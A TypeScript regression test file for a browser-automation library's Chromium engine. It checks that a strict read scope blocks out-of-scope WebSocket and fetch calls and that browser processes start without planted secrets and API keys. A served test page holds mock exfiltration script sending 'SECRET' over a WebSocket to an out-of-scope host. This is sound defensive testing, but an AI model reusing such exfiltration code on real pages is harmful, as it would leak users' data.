/**
 * Regression tests for the 2026-12 security review, Chromium engine:
 *   F9  strict task scope (`subresources: 'read'`) covers WebSockets (p9).
 *   F16 the browser process never sees und secrets / API keys in its environment.
 */
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { chromium } from 'playwright-core';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { createBrowser } from '../src/index.js';
import { PlaywrightEngine, CHROMIUM_CAPABILITIES } from '../src/engines/chromium.js';
import { spawnServer, waitForReadyFile } from '../src/engines/process.js';
import { hasChromium, tmpDir } from './helpers.js';

describe.skipIf(!hasChromium)('F9: strict scope and WebSockets (chromium)', () => {
  let srv: http.Server;
  let port: number;
  const hits: string[] = [];
  beforeAll(async () => {
    srv = http.createServer((q, r) => {
      hits.push(`HTTP ${q.headers.host}${q.url}`);
      r.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' });
      r.end(`<p>hello</p><script>
        const port = location.port;
        fetch('http://localhost:' + port + '/fetch-exfil?d=1').catch(() => {});
        const ws = new WebSocket('ws://localhost:' + port + '/ws-exfil?d=SECRET'); ws.onopen = () => ws.send('data');
        const own = new WebSocket('ws://127.0.0.1:' + port + '/ws-own');
      </script>`);
    });
    srv.on('upgrade', (q, sock) => {
      hits.push(`WS ${q.headers.host}${q.url}`);
      sock.end('HTTP/1.1 400 Bad\r\n\r\n');
    });
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
    port = (srv.address() as AddressInfo).port;
  });
  afterAll(() => new Promise<void>((r) => srv.close(() => r())));

  it('a WebSocket outside the read scope never connects; one inside does', { timeout: 60_000 }, async () => {
    const b = await createBrowser({ engine: 'chromium', memory: false, policy: { allowPrivateNetwork: true, scope: { read: [`http://127.0.0.1:${port}`], subresources: 'read' } } });
    try {
      const p = await b.newPage();
      await p.goto(`http://127.0.0.1:${port}/`);
      const until = Date.now() + 5000;
      while (!hits.some((h) => h.startsWith('WS 127.0.0.1')) && Date.now() < until) await new Promise((r) => setTimeout(r, 100));
      await new Promise((r) => setTimeout(r, 500));
      expect(hits.filter((h) => h.includes('localhost'))).toEqual([]);
      expect(hits.some((h) => h.startsWith(`WS 127.0.0.1:${port}/ws-own`))).toBe(true);
    } finally {
      await b.close();
    }
  });
});

describe('F16: browser processes get a scrubbed environment', () => {
  const planted = { UND_SECRET_BANK: 'vault-secret-value', UND_SERVE_TOKEN: 'serve-token-value-123', UND_AUDIT_KEY: 'audit-key', ANTHROPIC_API_KEY: 'sk-ant-x', OPENAI_API_KEY: 'sk-x', GITHUB_TOKEN: 'ghp_x', MY_SERVICE_SECRET: 's' };
  const withPlanted = async (fn: () => Promise<void>) => {
    const prev = Object.fromEntries(Object.keys(planted).map((k) => [k, process.env[k]]));
    Object.assign(process.env, planted);
    try {
      await fn();
    } finally {
      for (const [k, v] of Object.entries(prev)) {
        if (v === undefined) Reflect.deleteProperty(process.env, k);
        else process.env[k] = v;
      }
    }
  };

  it('chromium.launch gets an env without und secrets or API keys', async () => {
    await withPlanted(async () => {
      const spy = vi.spyOn(chromium, 'launch').mockRejectedValue(new Error('stop here'));
      try {
        await new PlaywrightEngine('chromium', 'launch', 100, CHROMIUM_CAPABILITIES).launch().catch(() => undefined);
        expect(spy).toHaveBeenCalledTimes(1);
        const env = spy.mock.calls[0]![0]!.env!;
        expect(env).toBeDefined();
        for (const k of Object.keys(planted)) expect(env[k], k).toBeUndefined();
        expect(env.PATH ?? env.Path).toBeDefined();
      } finally {
        spy.mockRestore();
      }
    });
  });

  it('managed engine processes (spawnServer) get the same scrubbed env, keeping their own engine settings', async () => {
    const dir = tmpDir('und-env-');
    const script = path.join(dir, 'dump-env.mjs');
    fs.writeFileSync(script, "import fs from 'node:fs'; const rf = process.argv[process.argv.indexOf('--ready-file') + 1]; fs.writeFileSync(rf + '.env', JSON.stringify(process.env)); fs.writeFileSync(rf, JSON.stringify({ pid: process.pid, port: 4321 })); setInterval(() => {}, 1000);");
    const rf = path.join(dir, 'ready.json');
    await withPlanted(async () => {
      const srv = await spawnServer({ bin: script, args: ['--ready-file', rf], env: { ...process.env, OBSCURA_CDP_TOKEN: 'engine-token' }, ready: (_c, sig) => waitForReadyFile(rf, sig) });
      try {
        const env = JSON.parse(fs.readFileSync(rf + '.env', 'utf8')) as Record<string, string>;
        for (const k of Object.keys(planted)) expect(env[k], k).toBeUndefined();
        expect(env.OBSCURA_CDP_TOKEN).toBe('engine-token');
      } finally {
        srv.kill();
        await srv.exited;
      }
    });
    fs.rmSync(dir, { recursive: true, force: true });
  });
});
